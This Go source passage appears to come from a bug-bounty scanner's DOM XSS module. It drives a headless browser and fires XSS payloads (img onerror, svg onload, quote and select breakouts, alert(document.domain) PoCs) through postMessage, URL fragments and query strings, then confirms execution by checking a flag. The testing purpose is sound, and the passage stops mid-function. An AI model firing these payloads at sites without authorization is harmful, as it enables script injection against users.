// Package domxss tests for DOM-based Cross-Site Scripting via
// postMessage: a page that listens for "message" events and inserts
// the message's data into the DOM unsanitized (via innerHTML,
// document.write, jQuery .html(), etc.) is exploitable by any other
// origin the page will accept a message from -- often any origin at
// all, since a huge fraction of real listeners skip the
// event.origin check entirely.
//
// This can't be checked with a plain HTTP client the way every other
// injection check in this project works: there is no server-side
// request/response involved at all, only client-side JavaScript
// behavior in an already-loaded page. So instead of static source
// analysis (which would mean parsing arbitrary minified/bundled JS
// and reasoning about what a given listener does with its argument --
// unreliable and easy to both miss and misfire on), this drives the
// real, already-loaded browser tab: post several small HTML payloads
// to the page itself via window.postMessage, each payload's only
// purpose being to set a distinctive global flag if it ever actually
// gets parsed as markup and rendered (an <img onerror> or <svg
// onload> that never fires unless a real DOM sink actually inserted
// it) -- then read that flag back. A flag ending up set is direct,
// mechanical proof some "message" listener on this page took
// attacker-controlled data and rendered it as HTML, not a guess about
// what the page's JS might do.
//
// Posting to window from within the page's own JS context makes the
// message's origin equal to the page's own origin (not a real
// attacker's) -- this can't fool a listener that properly checks
// event.origin against an explicit allow-list, which is exactly
// correct: such a listener isn't vulnerable to this class of bug
// either. It only (and correctly) flags listeners with no origin
// check at all, which is the common real-world case this technique
// targets, matching how HackerOne's own two reports of this exact bug
// class (DOM XSS in www.hackerone.com via postMessage) described the
// underlying flaw.
package domxss

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"net/url"
	"strings"
	"time"

	"github.com/go-rod/rod"
	"github.com/go-rod/rod/lib/proto"

	"bbtool/internal/modules/openredirect"
	"bbtool/internal/modules/xssverify"
)

// percentEncodeForQuery percent-encodes s for safe use in a raw query
// string, using "%20" for a space rather than url.QueryEscape's own
// "+" -- see TestLocationSearch's own doc comment on why that
// distinction matters for a payload a page will run straight through
// decodeURIComponent (which never treats "+" as a space).
func percentEncodeForQuery(s string) string {
	return strings.ReplaceAll(url.QueryEscape(s), "+", "%20")
}

// percentEncodeMinimal is percentEncodeForQuery's own fallback: encodes
// ONLY the characters a payload structurally cannot survive as raw
// bytes in a URL at all (space, "%" itself, and anything outside
// printable ASCII) plus the few characters this package's own HTML
// payloads need delimited (the quote character an attribute breakout
// uses, "<", ">") -- deliberately leaving every one of decodeURI's own
// preserved/reserved characters (; / ? : @ & = + $ , #) completely raw
// and unencoded.
//
// Found live (2026-09-30, a real DVWA DOM-XSS target): decodeURI (as
// opposed to decodeURIComponent) is standard, documented JS behavior
// that deliberately does NOT decode a percent-encoded RESERVED
// character back to its literal form -- DVWA's own vulnerable script
// calls decodeURI(lang) directly. A payload run through
// percentEncodeForQuery first (every "=" inside an event-handler's own
// JS assignment, e.g. onerror="window.FLAG='x'", becomes "%3D") comes
// back from decodeURI with those "%3D" sequences STILL literal, not
// restored to "=" -- which corrupts not just the JS assignment but the
// surrounding HTML tag's own attribute syntax (onerror%3D"..." is not
// a recognized event-handler attribute at all, so nothing ever fires,
// even though the tag's POSITION in the DOM was otherwise exactly
// right). Not DVWA-specific: decodeURI is a real, standard, commonly-
// used API (MDN documents this exact distinction from
// decodeURIComponent as its whole reason to exist), so ANY target
// choosing it instead -- a real, unremarkable choice, not an obscure
// one -- would corrupt a fully-percent-encoded payload the identical
// way. Tried as a fallback, AFTER the fully-encoded delivery already
// failed to confirm, never in place of it: a page that decodes nothing
// at all (the more common case) needs the FULL encoding, or the
// browser's own query-string parsing would split an unencoded "&"/"#"
// apart before the page's own JS ever sees the payload whole.
func percentEncodeMinimal(s string) string {
	var b strings.Builder
	for _, r := range s {
		switch {
		case r == '<' || r == '>' || r == '"' || r == '\'' || r == ' ' || r == '%':
			fmt.Fprintf(&b, "%%%02X", r)
		case r > 126 || r < 32:
			b.WriteString(url.QueryEscape(string(r)))
		default:
			b.WriteRune(r)
		}
	}
	return b.String()
}

const SeverityHigh = "high"

// Finding is one observation from this package. RawRequest is always
// empty -- there is no HTTP request behind this finding, only an
// in-page JavaScript probe. Screenshot is a PNG capture of the page at
// the moment execution was confirmed -- ALWAYS populated (best-effort)
// for every Finding this package returns, since every one already
// represents a real, headless-browser-confirmed execution (see
// captureVisibleProof's own doc comment for why this is mandatory
// rather than conditional).
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
	Screenshot  []byte
}

// captureVisibleProof injects a short, unmissable red banner into the
// CURRENT live DOM before taking a PNG screenshot -- called only after
// a window flag already proved a payload executed. That flag alone
// (the mechanism every function in this package uses to confirm
// execution, deliberately never a native alert()/confirm() dialog --
// see xssverify.ExecutionScript's identical doc comment: a real dialog
// blocks further CDP calls to the tab, which would hang bbtool's own
// automation) produces a page that looks completely ordinary in a
// screenshot -- a silent property assignment has no visual effect at
// all, so a screenshot taken without this banner would be worthless as
// human-facing proof. This banner is independent of whatever payload
// shape actually fired (img/svg/select-breakout/attribute-breakout),
// so it works uniformly across every function below with no per-
// technique special-casing. Best-effort: a failure at either step
// (eval or screenshot) is silently swallowed -- proof capture is purely
// additive evidence on top of the already-confirmed finding, never a
// reason to withhold it.
func captureVisibleProof(page *rod.Page) []byte {
	_, _ = page.Timeout(evalTimeout).Eval(`() => {
		try {
			var d = document.createElement('div');
			d.textContent = 'XSS CONFIRMED (bbtool)';
			d.style.cssText = 'position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#e11;color:#fff;font:bold 18px monospace;padding:8px;text-align:center';
			(document.body || document.documentElement).appendChild(d);
		} catch (e) {}
	}`)
	data, err := page.Screenshot(true, &proto.PageCaptureScreenshot{Format: proto.PageCaptureScreenshotFormatPng})
	if err != nil {
		return nil
	}
	return data
}

const evalTimeout = 3 * time.Second

// probeJS posts a small catalog of self-describing HTML payloads to
// the page itself. Each one is inert unless something takes it and
// renders it as real markup (assigns it to innerHTML/outerHTML, feeds
// it to document.write, etc.) -- only then does its onerror/onload
// handler actually fire and record which variant worked.
const probeJS = `() => {
	window.__bbtoolDomXssHit = null;
	var payloads = [
		['img-onerror', '<img src=x onerror="window.__bbtoolDomXssHit=\'img-onerror\'">'],
		['svg-onload', '<svg onload="window.__bbtoolDomXssHit=\'svg-onload\'">']
	];
	payloads.forEach(function (p) {
		try { window.postMessage(p[1], '*'); } catch (e) {}
	});
}`

const readResultJS = `() => window.__bbtoolDomXssHit || ''`

// Test posts the probe payloads to page (already loaded at pageURL)
// and reports a Finding if any of them actually got rendered as HTML
// by one of the page's own "message" listeners.
func Test(page *rod.Page, pageURL string) *Finding {
	if _, err := page.Timeout(3 * time.Second).Eval(probeJS); err != nil {
		return nil
	}
	// postMessage delivery is a normal queued task, not synchronous --
	// give any listener a bounded moment to receive and act on it.
	_ = page.Timeout(2 * time.Second).WaitStable(400 * time.Millisecond)

	res, err := page.Timeout(3 * time.Second).Eval(readResultJS)
	if err != nil {
		return nil
	}
	hit := res.Value.Str()
	if hit == "" {
		return nil
	}

	return &Finding{
		Title:    "DOM-based Cross-Site Scripting (XSS) via postMessage",
		Severity: SeverityHigh, Exploited: true,
		Description: fmt.Sprintf("Posting a small HTML payload (variant %q) to this page via window.postMessage caused it to "+
			"actually be rendered as markup -- some \"message\" event listener on this page takes the message data and inserts "+
			"it into the DOM (innerHTML, document.write, or similar) without checking event.origin and without sanitizing the "+
			"content first. Any other origin can send this page a crafted message (via a popup, an iframe, or a malicious "+
			"link that opens this page and posts to it) to run arbitrary JavaScript in this site's origin. Manual PoC: with "+
			"this page open, run `window.postMessage('<img src=x onerror=alert(document.domain)>', '*')` in the browser's "+
			"own console -- a real alert() popup confirms it.", hit),
		Evidence:   "window.__bbtoolDomXssHit === " + hit + " after posting the probe payload",
		URL:        pageURL,
		Screenshot: captureVisibleProof(page),
	}
}

// randomFlagName returns a fresh, unguessable global-variable name so
// restorePage navigates page back to originalURL and gives it a brief
// moment to settle -- called via defer by every test in this package
// that navigates page away from the URL it was called with
// (TestLocationHash, TestRedirectParamScheme). Both are called from
// scan.go's onPageLoaded hook, which runs on the SAME shared crawl tab
// that authcrawl.Crawl's own main loop reads links/scripts from
// (extractPageDOM) immediately afterward -- without restoring first,
// that extraction would silently see whatever THIS test's own probe
// navigation left the tab showing (a blank page, a WAF's block page
// for the deliberately suspicious probe URL, ...) instead of the real
// crawled page, corrupting link discovery for that page and starving
// the rest of the crawl. Best-effort: if the restore navigation itself
// fails (the target genuinely became unreachable), there is nothing
// further this package can do about that -- the caller's own
// subsequent extraction will simply find nothing new from this page,
// same as any other unreachable-page case.
func restorePage(page *rod.Page, originalURL string) {
	if err := page.Timeout(5 * time.Second).Navigate(originalURL); err != nil {
		return
	}
	_ = page.Timeout(3 * time.Second).WaitStable(400 * time.Millisecond)
}

// randomFlagName returns a fresh, unguessable global-variable name so
// two calls in this package (or a coincidental identically-named global
// already on the page) can never be confused with each other.
func randomFlagName(prefix string) string {
	b := make([]byte, 6)
	_, _ = rand.Read(b)
	return prefix + hex.EncodeToString(b)
}

// hashPayloadVariants mirror probeJS's own onerror/onload marker
// bodies (same two sink shapes -- an <img> that fires on load failure,
// an <svg> that fires on load success -- covering both the common
// "assigned to innerHTML" and "inserted as a real element" cases),
// just delivered via the URL fragment/query string instead of
// postMessage.
//
// The select-breakout variant covers PortSwigger Web Security Academy's
// "DOM XSS in document.write sink using source location.search inside a
// select element": per HTML5 parsing rules, a <select> element's content
// model only accepts <option>/<optgroup> children -- a browser's parser
// silently drops an <img>/<svg> tag written there, so the first two
// variants alone never fire against this sink shape at all. The
// documented bypass closes the enclosing element first ("</select>") to
// escape back into the surrounding body context before the real payload
// tag, which a browser THEN parses normally.
//
// The attr-breakout variants cover a DIFFERENT, arguably even more
// common sink shape that none of the above catch: PortSwigger's own
// "DOM XSS in document.write sink using source location.search" lab
// (the PLAIN one, no "inside a select element" suffix) does
// document.write('<img src="/resources/images/tracker.gif?searchTerms='
// +query+'">') -- query lands INSIDE an ALREADY-OPEN, quoted src="..."
// attribute value. The HTML tokenizer's "attribute value (quoted)"
// state doesn't parse nested tags at all -- it just scans for the next
// matching quote character -- so a bare, unprefixed <img>/<svg> payload
// never becomes a new element there; it (and its own embedded quotes)
// just gets consumed as garbled literal attribute-value text, and no
// handler ever fires. '">'/"'>" first closes that still-open quoted
// value AND the enclosing tag itself, so whatever follows is back in
// normal body-parsing context.
//
// None of these variants need new confirm/exec logic: every one reuses
// the exact same window.<flagName> flag check, and every call site
// below already concatenates ALL variants into one combined payload and
// fires them together in a single navigation. The attr-breakout
// variants are listed FIRST so that, when the sink IS attribute-
// embedded, their leading quote+">" cleanly closes that context right
// away -- every variant listed after them (the plain/select-breakout
// ones included) is then in normal body-parsing context and behaves
// exactly as it already does today. Against a sink that ISN'T
// attribute-embedded (the cases these already-existing variants target),
// a leading '">'/"'>" is just 2-3 inert literal characters -- no
// regression for either already-working case.
// humanAlertPayload returns a short, classic alert()-based payload
// matching variantName's own delivery shape (see hashPayloadVariants) --
// meant for a HUMAN to paste into their OWN browser and manually verify/
// screenshot/report, never executed by bbtool itself. bbtool's own
// automated confirmation deliberately never uses alert() (see
// captureVisibleProof's own doc comment: a real dialog would hang its
// headless automation) -- but that constraint doesn't apply to a
// person manually testing in their own browser, where a real alert()
// popup is exactly the unambiguous, industry-standard proof a bug
// bounty report (or a PortSwigger Academy lab's own "solved" detection,
// which specifically watches for a real alert()/print() call) expects.
func humanAlertPayload(variantName string) string {
	switch variantName {
	case "attr-dquote-breakout-img-onerror":
		return `"><img src=x onerror=alert(document.domain)>`
	case "attr-dquote-breakout-svg-onload":
		return `"><svg onload=alert(document.domain)>`
	case "attr-squote-breakout-svg-onload":
		return `'><svg onload=alert(document.domain)>`
	case "hash-select-breakout-img-onerror":
		return `</select><img src=x onerror=alert(document.domain)>`
	default: // hash-img-onerror, hash-svg-onload, or any future variant
		return `<svg onload=alert(document.domain)>`
	}
}

func hashPayloadVariants(flagName string) []struct{ name, html string } {
	return []struct{ name, html string }{
		{"attr-dquote-breakout-img-onerror", fmt.Sprintf(`"><img src=x onerror="window.%s='attr-dquote-breakout-img-onerror'">`, flagName)},
		{"attr-dquote-breakout-svg-onload", fmt.Sprintf(`"><svg onload="window.%s='attr-dquote-breakout-svg-onload'">`, flagName)},
		{"attr-squote-breakout-svg-onload", fmt.Sprintf(`'><svg onload="window.%s='attr-squote-breakout-svg-onload'">`, flagName)},
		{"hash-img-onerror", fmt.Sprintf(`<img src=x onerror="window.%s='hash-img-onerror'">`, flagName)},
		{"hash-svg-onload", fmt.Sprintf(`<svg onload="window.%s='hash-svg-onload'">`, flagName)},
		{"hash-select-breakout-img-onerror", fmt.Sprintf(`</select><img src=x onerror="window.%s='hash-select-breakout-img-onerror'">`, flagName)},
	}
}

// TestLocationHash covers DOM XSS via the URL fragment (location.hash):
// client-side JS that reads location.hash (or location.href/document.URL
// and extracts the fragment) and passes it into a dangerous sink
// (innerHTML, document.write, eval, or -- as in a real disclosed report
// this technique generalizes from -- unsanitized hand-off into a
// third-party analytics/tracking library's own JS-generation code)
// without validation. A fragment is NEVER sent to the server -- it only
// ever exists in the browser -- so this is undetectable by any
// server-side/HTTP-only check; it can only be found by actually loading
// the page with a payload in the fragment and observing whether it
// executes, the same real-execution-proof standard probeJS already
// uses for postMessage.
func TestLocationHash(page *rod.Page, pageURL string, open ...TabOpener) *Finding {
	flagName := randomFlagName("__bbtoolDomXssHashHit_")
	base, err := url.Parse(pageURL)
	if err != nil {
		return nil
	}

	// Both payload variants are concatenated into ONE fragment and
	// tested together instead of one navigation per variant -- safe to
	// combine since each variant is a self-contained tag (<img>/<svg>)
	// that fires its own onerror/onload independent of whatever markup
	// sits next to it, and both already share the same flagName (only
	// the assigned VALUE differs: "hash-img-onerror" vs
	// "hash-svg-onload"), so reading that one flag back after loading
	// both together still unambiguously identifies which one actually
	// fired.
	variants := hashPayloadVariants(flagName)
	var combinedHTML string
	for _, v := range variants {
		combinedHTML += v.html
	}

	// Same encoding rationale as TestLocationSearch's own identical
	// pair (see its doc comment): a decodeURI-based sink (as opposed to
	// decodeURIComponent) never restores a percent-encoded RESERVED
	// character -- "=" most commonly, breaking every event-handler-
	// attribute-shaped payload here -- back to its literal form, so the
	// fully-encoded delivery alone would silently never fire on a page
	// using decodeURI. Both are percent-encoded manually (never via
	// url.URL's own Fragment field -- see prefix/testURLString below)
	// so this package controls exactly which characters survive.
	encodedPayloads := []string{percentEncodeForQuery(combinedHTML), percentEncodeMinimal(combinedHTML)}

	baseNoFragment := *base
	baseNoFragment.Fragment = ""
	baseNoFragment.RawFragment = ""
	prefix := baseNoFragment.String()

	// Same "candidate slots" idea as TestLocationSearch (see its own doc
	// comment for the full rationale): a bare fragment
	// (location.hash.substring(1) read directly, no key=value parsing)
	// PLUS every real key this page's own script was observed reading.
	// discoverSearchParamKeys patches String.prototype.indexOf/split
	// GLOBALLY, not scoped to location.search specifically, so a script
	// that does document.location.href.indexOf("default=") -- reading
	// the FRAGMENT portion of href, exactly DVWA's own real High-level
	// DOM XSS source (found live, 2026-09-30) -- is discovered here too,
	// without "default" ever needing to be hardcoded as a guess. A small
	// static fallback list covers whatever that discovery pass didn't
	// catch (e.g. the key is only read from a hashchange listener that
	// never fires on this plain discovery load).
	candidateSlots := append([]string{""}, discoverSearchParamKeys(page, pageURL)...)
	candidateSlots = append(candidateSlots, "default", "lang", "language", "locale", "redirect", "url", "page")
	seenSlot := map[string]bool{}
	var slots []string
	for _, s := range candidateSlots {
		if seenSlot[s] {
			continue
		}
		seenSlot[s] = true
		slots = append(slots, s)
	}

	// Restore page back to its ORIGINAL url before returning, on every
	// exit path from here on -- see restorePage's own doc comment for
	// why this matters: page is the SAME shared tab scan.go's crawl
	// loop reads links/scripts from immediately after this function
	// returns, and never re-navigates it first.
	defer restorePage(page, pageURL)

	// Each slot is independent (about:blank + full load per attempt), so
	// slots run spread across helper tabs -- see runAttempts.
	return runAttempts(page, firstOpener(open), len(slots), func(page *rod.Page, i int) *Finding {
		name := slots[i]
		var testURLString string
		var hit string
		for _, encodedPayload := range encodedPayloads {
			var frag strings.Builder
			if name != "" {
				frag.WriteString(name)
				frag.WriteByte('=')
			}
			frag.WriteString(encodedPayload)
			testURLString = prefix + "#" + frag.String()

			// Navigating from url to url#fragment (identical base URL,
			// only the fragment differs) is a same-document navigation
			// in a real browser -- it does NOT reload the page or
			// re-run inline scripts, only fires hashchange. Since the
			// vulnerable code pattern this targets typically reads
			// location.hash once at initial page load (not in a
			// hashchange listener, mirroring this package's own test
			// fixture), an in-place fragment change would never
			// actually re-trigger it. This matters for EVERY attempt
			// in this loop, not just the first -- consecutive
			// Navigate() calls here only ever differ by fragment, so
			// without bouncing through about:blank first, only the
			// very first slot/encoding attempt would ever get a real
			// fresh load and every later one would silently never
			// re-run the page's script at all.
			if err := page.Timeout(5 * time.Second).Navigate("about:blank"); err != nil {
				continue
			}
			if err := page.Timeout(5 * time.Second).Navigate(testURLString); err != nil {
				continue
			}
			_ = page.Timeout(3 * time.Second).WaitStable(400 * time.Millisecond)

			res, err := page.Timeout(3 * time.Second).Eval(fmt.Sprintf(`() => window.%s || ''`, flagName))
			if err != nil {
				continue
			}
			hit = res.Value.Str()
			if hit != "" {
				break
			}
		}
		if hit == "" {
			return nil
		}
		pocFragment := percentEncodeForQuery(humanAlertPayload(hit))
		if name != "" {
			pocFragment = name + "=" + pocFragment
		}
		pocURL := prefix + "#" + pocFragment
		return &Finding{
			Title:    "DOM-based Cross-Site Scripting (XSS) via URL fragment (location.hash)",
			Severity: SeverityHigh, Exploited: true,
			Description: fmt.Sprintf("Loading this page with a small HTML payload (variant %q) in the URL fragment "+
				"caused it to actually be rendered as markup -- client-side code on this page reads location.hash (or "+
				"an equivalent, like location.href/document.URL) and inserts it into the DOM (innerHTML, "+
				"document.write, or a similar sink -- possibly indirectly, via a third-party library the page hands "+
				"the fragment to) without sanitizing it first. Since a URL fragment is never sent to the server, this "+
				"requires no special request at all: a victim just needs to click a link with the payload already in "+
				"the fragment. Manual PoC (paste into your own browser -- a real alert() popup confirms it): %s", hit, pocURL),
			Evidence:   fmt.Sprintf("window.%s === %q after navigating to %s", flagName, hit, testURLString),
			URL:        pageURL,
			Screenshot: captureVisibleProof(page),
		}
	})
}

// TestLocationSearch covers DOM XSS via the URL query string
// (location.search): client-side JS that reads location.search --
// EITHER the whole raw string via location.search.substr(1)/slice(1)
// with no key=value parsing at all (PortSwigger Web Security Academy's
// own lab shape), or a specific parameter it looks for (a "search box
// echo" pattern) -- and passes it into a dangerous sink (document.write,
// innerHTML, a jQuery selector/attribute sink -- this test can't tell
// which, same limitation TestLocationHash/Test already have) without
// sanitizing it first. Covers 3 distinct PortSwigger labs at once
// ("DOM XSS in document.write sink using source location.search",
// "...innerHTML sink...", "...jQuery anchor href attribute sink...")
// since this package's own real-execution-proof technique is sink-
// agnostic by design -- it only ever proves SOMETHING rendered the
// payload as markup, never which specific sink did it.
//
// This is a genuinely different vulnerability class from reflectedxss's
// own query-parameter checks (see that package's doc comment): those
// require the SERVER to echo the value back in the HTTP response body;
// this requires nothing from the server at all -- only that some
// CLIENT-SIDE script reads location.search directly. A page whose
// server-side response never reflects a parameter (reflectedxss finds
// nothing) can still be vulnerable here, and vice versa.
// urlSearchParamsKeyLoggerJS is injected via Page.EvalOnNewDocument
// BEFORE any of the target page's own scripts run, so it's already in
// place the instant the page's own client-side code executes. Two
// independent instrumentation techniques feed the SAME
// __bbtoolDomXssSearchKeysSeen array, covering the two dominant ways a
// page reads a NAMED key out of the URL:
//
//  1. URLSearchParams.prototype.get/getAll/has -- the standard, modern
//     way (PortSwigger Web Security Academy's own "...inside a select
//     element" lab, "storeId").
//  2. String.prototype.indexOf/split, when called with a "key="-shaped
//     argument (a trailing "=", length > 1) -- the classic hand-rolled
//     parsing idiom `location.href.indexOf("default=")` + substring, or
//     `location.search.split("key=")[1]`, that plenty of real,
//     especially older, code still uses instead of the URLSearchParams
//     API. Found live (2026-09-30, a real DVWA DOM-XSS target): its own
//     vulnerable script is exactly `document.location.href.indexOf(
//     "default=")` -- URLSearchParams-only discovery would never see
//     "default" as a candidate key at all, and it isn't a guessable
//     "common" name the way "search"/"q"/"storeId" are, so the static
//     fallback list would never catch it either. Not scoped to only
//     calls made ON a location-derived string (identifying the exact
//     receiver reliably, from inside a generic prototype patch, isn't
//     worth the complexity) -- an indexOf/split call elsewhere in the
//     page that happens to search for a "key="-shaped literal is
//     extremely unlikely and, even if it happens, only adds one extra
//     harmless candidate slot to probe; this is pure discovery, never
//     itself the basis for any finding.
//
// Wrapped in try/catch throughout: this script runs before the page's
// own scripts, so if patching failed for any reason (some future
// browser marking these non-configurable, for instance), the page must
// still load and run normally -- never worth risking a real
// false-negative (the page silently failing to load at all) to gain
// this one, purely additive discovery signal.
const urlSearchParamsKeyLoggerJS = `(function() {
  try {
    window.__bbtoolDomXssSearchKeysSeen = [];
    var record = function(key) {
      try { window.__bbtoolDomXssSearchKeysSeen.push(String(key)); } catch (e) {}
    };
    var proto = window.URLSearchParams && window.URLSearchParams.prototype;
    if (proto) {
      ['get', 'getAll', 'has'].forEach(function(method) {
        var orig = proto[method];
        if (typeof orig !== 'function') return;
        proto[method] = function(key) {
          record(key);
          return orig.apply(this, arguments);
        };
      });
    }
    var recordKeyEqualsArg = function(args) {
      var needle = args.length > 0 ? args[0] : undefined;
      if (typeof needle === 'string' && needle.length > 1 && needle.charAt(needle.length - 1) === '=') {
        record(needle.slice(0, -1));
      }
    };
    var origIndexOf = String.prototype.indexOf;
    String.prototype.indexOf = function() {
      recordKeyEqualsArg(arguments);
      return origIndexOf.apply(this, arguments);
    };
    var origSplit = String.prototype.split;
    String.prototype.split = function() {
      recordKeyEqualsArg(arguments);
      return origSplit.apply(this, arguments);
    };
  } catch (e) {}
})();`

// discoverSearchParamKeys replaces guessing at a fixed list of common
// parameter names with ground truth: it loads pageURL completely
// normally (no payload at all -- existing query string, if any, is
// preserved via a separate Navigate to pageURL itself), with
// urlSearchParamsKeyLoggerJS already active, then reads back every key
// the page's own JavaScript actually asked URLSearchParams for. This
// runs regardless of whatever value that key currently holds (a page
// checking `if (store) {...}` still calls .get('storeId') to find out,
// even when store ends up empty/falsy on this plain load) -- so a
// single harmless navigation is enough to learn the real key name(s),
// no need to already know them. Returns nil (not an error) on any
// failure -- this is a purely additive discovery step layered on top of
// the existing static candidate-name list, never a replacement it can
// block on.
func discoverSearchParamKeys(page *rod.Page, pageURL string) []string {
	remove, err := page.EvalOnNewDocument(urlSearchParamsKeyLoggerJS)
	if err != nil {
		return nil
	}
	defer func() { _ = remove() }()

	if err := page.Timeout(5 * time.Second).Navigate(pageURL); err != nil {
		return nil
	}
	_ = page.Timeout(3 * time.Second).WaitStable(400 * time.Millisecond)

	res, err := page.Timeout(3 * time.Second).Eval(
		`() => (window.__bbtoolDomXssSearchKeysSeen || []).join(',')`)
	if err != nil {
		return nil
	}
	joined := res.Value.Str()
	if joined == "" {
		return nil
	}

	seen := map[string]bool{}
	var keys []string
	for _, k := range strings.Split(joined, ",") {
		k = strings.TrimSpace(k)
		if k == "" || k == "undefined" || k == "null" || seen[k] {
			continue
		}
		seen[k] = true
		keys = append(keys, k)
	}
	return keys
}

// queryTarget abstracts away WHERE a query string actually lives for a
// given page, so TestLocationSearch/TestLocationSearchJSEval don't need
// their own copy of this distinction: a plain page's query lives in the
// URL's real RawQuery (before any "#"), but a hash-routed single-page
// app's OWN client-side router (Angular/Vue/React, all commonly
// configured this way) reads its query params from INSIDE the
// fragment, via a history API that never touches the real
// window.location.search at all -- an HTTP request to this page's
// REAL query string never reaches that router, and the injected
// payload never gets anywhere near the vulnerable render it's meant to
// trigger. Returns the page's existing query (to preserve, same as
// every other candidate slot already does) and a setter that places a
// combined query string in the right spot for THIS specific page.
//
// Found live (2026-10-09, OWASP Juice Shop): the search endpoint
// ("DOM XSS via product search" -- a real, independently-confirmed
// vulnerability class, per actual pentest report research) sits behind
// hash routing (".../#/search?q=..."); both of these checks built
// their test URL with testURL.RawQuery = ..., landing the payload
// BEFORE the "#" where Angular's router never reads it -- structurally
// identical to the pageTestSignature/formsToQueryURLs/sameLoginPage
// hash-route-blindness bugs fixed earlier this same session, just one
// more place that same assumption had never been updated.
//
// buildURL takes query ALREADY percent-encoded (this package's own
// percentEncodeForQuery/percentEncodeMinimal) and returns the final,
// literal URL string to navigate to -- not a *url.URL to call
// .String() on. That distinction matters: url.URL's RawQuery field is
// used verbatim when serializing (exactly why the original, non-hash-
// route code already worked), but its Fragment field is NOT -- Go
// always re-escapes whatever is stored in Fragment, so a pre-encoded
// "%22" placed there comes out as "%2522" (the "%" itself escaped a
// second time). Found live debugging this exact fix: every hash-route
// navigation came out double-encoded, so the payload that reached the
// page's own decodeURIComponent/URLSearchParams call was still
// percent-encoded text, never real markup, and nothing ever executed.
// Building the final string directly (scheme://host/path, un-escaped
// fragment path + query appended by hand) sidesteps Fragment's
// re-encoding entirely.
func queryTarget(base *url.URL) (buildURL func(query string) string, existingQuery string) {
	if strings.HasPrefix(base.Fragment, "/") {
		fragPath := base.Fragment
		existing := ""
		if i := strings.IndexByte(fragPath, '?'); i >= 0 {
			existing = fragPath[i+1:]
			fragPath = fragPath[:i]
		}
		plain := *base
		plain.Fragment = ""
		plain.RawFragment = ""
		prefix := plain.String()
		return func(query string) string {
			if query == "" {
				return prefix + "#" + fragPath
			}
			return prefix + "#" + fragPath + "?" + query
		}, existing
	}
	return func(query string) string {
		u := *base
		u.RawQuery = query
		return u.String()
	}, base.Query().Encode()
}

func TestLocationSearch(page *rod.Page, pageURL string, open ...TabOpener) *Finding {
	flagName := randomFlagName("__bbtoolDomXssSearchHit_")
	base, err := url.Parse(pageURL)
	if err != nil {
		return nil
	}
	variants := hashPayloadVariants(flagName)
	var combinedHTML string
	for _, v := range variants {
		combinedHTML += v.html
	}

	// Built manually with percentEncodeForQuery rather than
	// url.Values.Encode() (which is what base.Query()/url.Values{}.Set
	// would otherwise use): both url.QueryEscape and url.Values.Encode
	// encode a space as "+" (the application/x-www-form-urlencoded
	// convention), but a page doing a plain
	// decodeURIComponent(location.search...) -- never
	// URLSearchParams-based form-decoding -- does NOT convert "+" back
	// to a real space, so a raw "+" sitting between an attribute name
	// and its value (e.g. <img src=x onerror=...>, which has 2 real
	// spaces) would survive as a literal "+" character and corrupt the
	// tag. Found live testing this exact function.
	//
	// Two candidate encodings of the SAME payload, tried in order --
	// see percentEncodeMinimal's own doc comment for why a second,
	// lighter encoding matters at all: a decodeURI-based sink (as
	// opposed to decodeURIComponent) never restores a percent-encoded
	// reserved character ("=" most commonly, breaking every event-
	// handler-attribute-shaped payload this package sends) back to its
	// literal form, so the fully-encoded delivery alone would silently
	// never fire there.
	encodedPayloads := []string{percentEncodeForQuery(combinedHTML), percentEncodeMinimal(combinedHTML)}

	// The same payload is tried under several DIFFERENT delivery slots
	// -- a bare, unnamed leading segment (what a page reading
	// location.search.substr(1) DIRECTLY, with no key=value parsing at
	// all, actually sees) plus every REAL parameter name this page's own
	// client-side code was actually observed asking URLSearchParams for
	// (discoverSearchParamKeys, see its own doc comment), with a fixed
	// list of common "search box echo" names appended as a fallback for
	// whatever that discovery pass didn't/couldn't catch (a page using a
	// hand-rolled parser instead of URLSearchParams, most commonly).
	// Found live (2026-09-27) against PortSwigger Web Security Academy's
	// own "...inside a select element" lab: that lab's real parameter
	// ("storeId") wasn't in the old static-only list at all, so it was
	// never even attempted -- a fixed guess list can never keep up with
	// every real target's own naming, and it was already growing purely
	// reactively, one missed lab/bug bounty target at a time. Discovery
	// finds the actual name directly instead of guessing it.
	//
	// Each slot gets its OWN separate navigation now, rather than all of
	// them riding together in one combined query string (this package's
	// original design). That combined-request approach repeated the
	// FULL multi-variant payload six times over (once bare + once per
	// named slot) in a single URL -- harmless back when hashPayloadVariants
	// had only 3 short variants, but a real, live regression the moment
	// more variants were added (see that function's own attr-breakout
	// addition): the resulting ~3600-character URL got flatly rejected
	// by PortSwigger's own lab server with HTTP 400 "Request path too
	// long" before the vulnerable script ever even rendered, silently
	// producing "no finding" against a lab this exact function exists to
	// catch. Testing one slot per navigation keeps every individual
	// URL's length bounded to roughly the payload's own size, regardless
	// of how many payload variants or candidate parameter names exist --
	// the same "don't cram everything into one request" fix this
	// project's own reflectedxss/storedxss packages already apply per
	// FIELD, just applied here per query-delivery-slot instead.
	buildURL, existing := queryTarget(base)

	candidateSlots := append([]string{""}, discoverSearchParamKeys(page, pageURL)...)
	candidateSlots = append(candidateSlots, "search", "q", "query", "term", "s", "storeId", "location", "region", "country")
	seenSlot := map[string]bool{}
	var slots []string
	for _, s := range candidateSlots {
		if seenSlot[s] {
			continue
		}
		seenSlot[s] = true
		slots = append(slots, s)
	}

	// Same reasoning as TestLocationHash's own identical restore -- see
	// its doc comment: page is the SAME shared tab the crawl loop reads
	// links/scripts from immediately after this function returns.
	defer restorePage(page, pageURL)

	// Every slot is an independent full navigation, so they run spread
	// across helper tabs (runAttempts) -- same slots, same encodings, same
	// order of preference for the reported finding; only faster.
	return runAttempts(page, firstOpener(open), len(slots), func(page *rod.Page, i int) *Finding {
		name := slots[i]
		var testURLStr string
		var hit string
		for _, encodedPayload := range encodedPayloads {
			var rawQuery strings.Builder
			if name == "" {
				rawQuery.WriteString(encodedPayload)
			} else {
				rawQuery.WriteString(name)
				rawQuery.WriteByte('=')
				rawQuery.WriteString(encodedPayload)
			}
			if existing != "" {
				rawQuery.WriteByte('&')
				rawQuery.WriteString(existing)
			}
			testURLStr = buildURL(rawQuery.String())

			if err := page.Timeout(5 * time.Second).Navigate(testURLStr); err != nil {
				continue
			}
			_ = page.Timeout(3 * time.Second).WaitStable(400 * time.Millisecond)

